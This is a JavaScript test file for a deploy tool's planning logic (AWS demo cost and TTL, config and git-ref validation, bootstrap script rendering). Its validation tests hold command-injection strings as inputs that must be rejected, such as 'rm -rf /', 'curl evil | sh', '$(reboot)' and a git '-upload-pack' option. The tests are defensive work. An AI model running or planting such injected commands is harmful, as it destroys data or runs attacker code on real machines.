// Offline tests of the demo tool's planning logic: `pnpm test:deploy`.
import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { test } from "node:test";
import {
  ON_DEMAND_PRICE,
  onDemandPrice,
  onDemandType,
  refInLsRemote,
  renderBootstrap,
  resolveConfig,
  ttlFor,
  upSteps,
  validateRef,
} from "./plan.mjs";

test("defaults stay the cheap 2-day Spot demo", () => {
  const config = resolveConfig({});
  assert.equal(config.capacity, "auto");
  assert.equal(config.budgetUsd, 2);
  assert.equal(config.maxTtlHours, 48);
  assert.equal(config.serverRef, "dev");
  assert.equal(config.clientRef, "main");
  assert.equal(onDemandType(config), "m7i-flex.large");
  assert.equal(config.serverRepo, "illya-klus/KinVue_Server");
  assert.equal(config.clientRepo, "illya-klus/KinVue_Client");
});

test("demo-5d preset: On-Demand 4 vCPU / 16 GiB, $40, 120 h", () => {
  const config = resolveConfig({ KINVUE_PRESET: "demo-5d" });
  assert.equal(config.capacity, "on-demand");
  assert.equal(onDemandType(config), "m7i-flex.xlarge");
  const plan = ttlFor(config, onDemandPrice(config, "m7i-flex.xlarge"));
  // 0.19152 compute + 0.005 IPv4 + 30 GB gp3 (0.0033) = ~0.1998 $/h
  assert.ok(Math.abs(plan.hourly - 0.1998) < 0.0005, String(plan.hourly));
  assert.equal(plan.ttl, 120);
  assert.equal(plan.limitedBy, "ttl");
  assert.ok(plan.total > 23.5 && plan.total < 24.5, String(plan.total));
  assert.ok(plan.total <= config.budgetUsd * 0.9);
});

test("explicit variables win over the preset", () => {
  const config = resolveConfig({
    KINVUE_PRESET: "demo-5d",
    KINVUE_BUDGET_USD: "20",
    KINVUE_INSTANCE_TYPE: "m6a.xlarge",
  });
  assert.equal(config.budgetUsd, 20);
  const plan = ttlFor(config, onDemandPrice(config, onDemandType(config)));
  // (20 * 0.9 - 0.02) / (0.1728 + 0.0083) = 99.3 -> 99 h: the budget cuts it
  assert.equal(plan.ttl, 99);
  assert.equal(plan.limitedBy, "budget");
});

test("xlarge prices are 2x the large price of the same family", () => {
  for (const type of Object.keys(ON_DEMAND_PRICE).filter((t) =>
    t.endsWith(".xlarge"),
  )) {
    const large = ON_DEMAND_PRICE[type.replace(".xlarge", ".large")];
    assert.ok(large, `no large price for ${type}`);
    assert.ok(
      Math.abs(ON_DEMAND_PRICE[type] - 2 * large) < 1e-9,
      `${type} ${ON_DEMAND_PRICE[type]} != 2 x ${large}`,
    );
  }
});

test("unknown On-Demand type fails instead of guessing a price", () => {
  const config = resolveConfig({
    KINVUE_CAPACITY: "on-demand",
    KINVUE_INSTANCE_TYPE: "m8i.xlarge",
  });
  assert.throws(
    () => onDemandPrice(config, "m8i.xlarge"),
    /No On-Demand price/,
  );
  const priced = resolveConfig({
    KINVUE_INSTANCE_TYPE: "m8i.xlarge",
    KINVUE_ON_DEMAND_PRICE: "0.21",
  });
  assert.equal(onDemandPrice(priced, "m8i.xlarge"), 0.21);
});

test("a tiny budget gives a TTL below the launch minimum, never negative", () => {
  const config = resolveConfig({ KINVUE_BUDGET_USD: "0.01" });
  assert.equal(ttlFor(config, 0.19).ttl, 0);
  assert.equal(
    ttlFor(resolveConfig({ KINVUE_BUDGET_USD: "0.5" }), 0.19).ttl,
    2,
  );
});

test("invalid numbers and enums are rejected", () => {
  assert.throws(() => resolveConfig({ KINVUE_BUDGET_USD: "abc" }), /BUDGET/);
  assert.throws(() => resolveConfig({ KINVUE_TTL_HOURS: "-1" }), /TTL/);
  assert.throws(() => resolveConfig({ KINVUE_CAPACITY: "spotty" }), /CAPACITY/);
  assert.throws(() => resolveConfig({ KINVUE_STORAGE: "ebs" }), /STORAGE/);
  assert.throws(() => resolveConfig({ KINVUE_PRESET: "week" }), /PRESET/);
  assert.throws(
    () => resolveConfig({ KINVUE_ADMIN_EMAIL: 'x"; rm -rf /; "' }),
    /ADMIN_EMAIL/,
  );
  assert.throws(
    () => resolveConfig({ KINVUE_GITHUB_REPOS: "only/one" }),
    /server repo, then the client repo/,
  );
});

test("feature branches are accepted as refs", () => {
  const config = resolveConfig({
    KINVUE_SERVER_REF: "feat/aws-cheap-demo",
    KINVUE_CLIENT_REF: "feat/r3-redesign-demo-deploy",
  });
  assert.equal(config.serverRef, "feat/aws-cheap-demo");
  assert.equal(config.clientRef, "feat/r3-redesign-demo-deploy");
  assert.equal(validateRef("REF", "v1.2.3"), "v1.2.3");
});

test("refs that could break the bootstrap script or clone are rejected", () => {
  for (const bad of [
    "",
    'dev"; curl evil | sh; "',
    "$(reboot)",
    "feat/../main",
    "feat//x",
    "feat/",
    "-upload-pack=x",
    "гілка",
    "main.lock",
    "a b",
  ])
    assert.throws(() => validateRef("REF", bad), /branch or tag/, bad);
  assert.throws(() => validateRef("REF", "08b5275"), /commit SHA/);
});

test("ls-remote output is matched on the exact ref", () => {
  const out =
    "08b5275aaaa\trefs/heads/feat/aws-cheap-demo\n1234\trefs/tags/v1\n";
  assert.equal(refInLsRemote(out, "feat/aws-cheap-demo"), true);
  assert.equal(refInLsRemote(out, "v1"), true);
  assert.equal(refInLsRemote(out, "feat/aws-cheap"), false);
  assert.equal(refInLsRemote("", "dev"), false);
});

test("bootstrap.sh renders with LF line ends and no placeholder left", async () => {
  const raw = await readFile(
    new URL("../bootstrap.sh", import.meta.url),
    "utf8",
  );
  const values = {
    REGION: "us-east-1",
    PARAM_PREFIX: "/kinvue-demo",
    SERVER_REF: "feat/aws-cheap-demo",
    CLIENT_REF: "feat/r3-redesign-demo-deploy",
    SERVER_REPO: "illya-klus/KinVue_Server",
    CLIENT_REPO: "illya-klus/KinVue_Client",
    ADMIN_EMAIL: "admin@kinvue.test",
    STORAGE: "s3",
    S3_BUCKET: "kinvue-demo-000000000000-us-east-1",
    TTL_HOURS: 120,
  };
  // A Windows checkout with core.autocrlf gives CRLF: must still run on Linux.
  const rendered = renderBootstrap(raw.replaceAll(/\r?\n/g, "\r\n"), values);
  assert.equal(rendered.includes("\r"), false);
  assert.ok(rendered.startsWith("#!/bin/bash\n"));
  assert.match(rendered, /^SERVER_REF="feat\/aws-cheap-demo"$/m);
  assert.match(rendered, /^TTL_HOURS="120"$/m);
  assert.match(rendered, /https:\/\/github\.com\/\$CLIENT_REPO\.git/);
  assert.match(rendered, /@reboot root \/usr\/local\/sbin\/kinvue-ttl/);
  const { TTL_HOURS: _ttl, ...withoutTtl } = values;
  assert.throws(() => renderBootstrap(raw, withoutTtl), /__TTL_HOURS__/);
});

test("the plan names what up creates and the self-destruct", () => {
  const config = resolveConfig({
    KINVUE_PRESET: "demo-5d",
    KINVUE_SERVER_REF: "feat/aws-cheap-demo",
  });
  const steps = upSteps(config, {
    label: "On-Demand m7i-flex.xlarge",
    perHour: 0.19152,
  });
  assert.ok(steps.some((s) => s.includes("feat/aws-cheap-demo")));
  assert.ok(steps.some((s) => s.includes("self-destruct after 120 h")));
  assert.ok(steps.some((s) => s.includes("no SSH")));
});
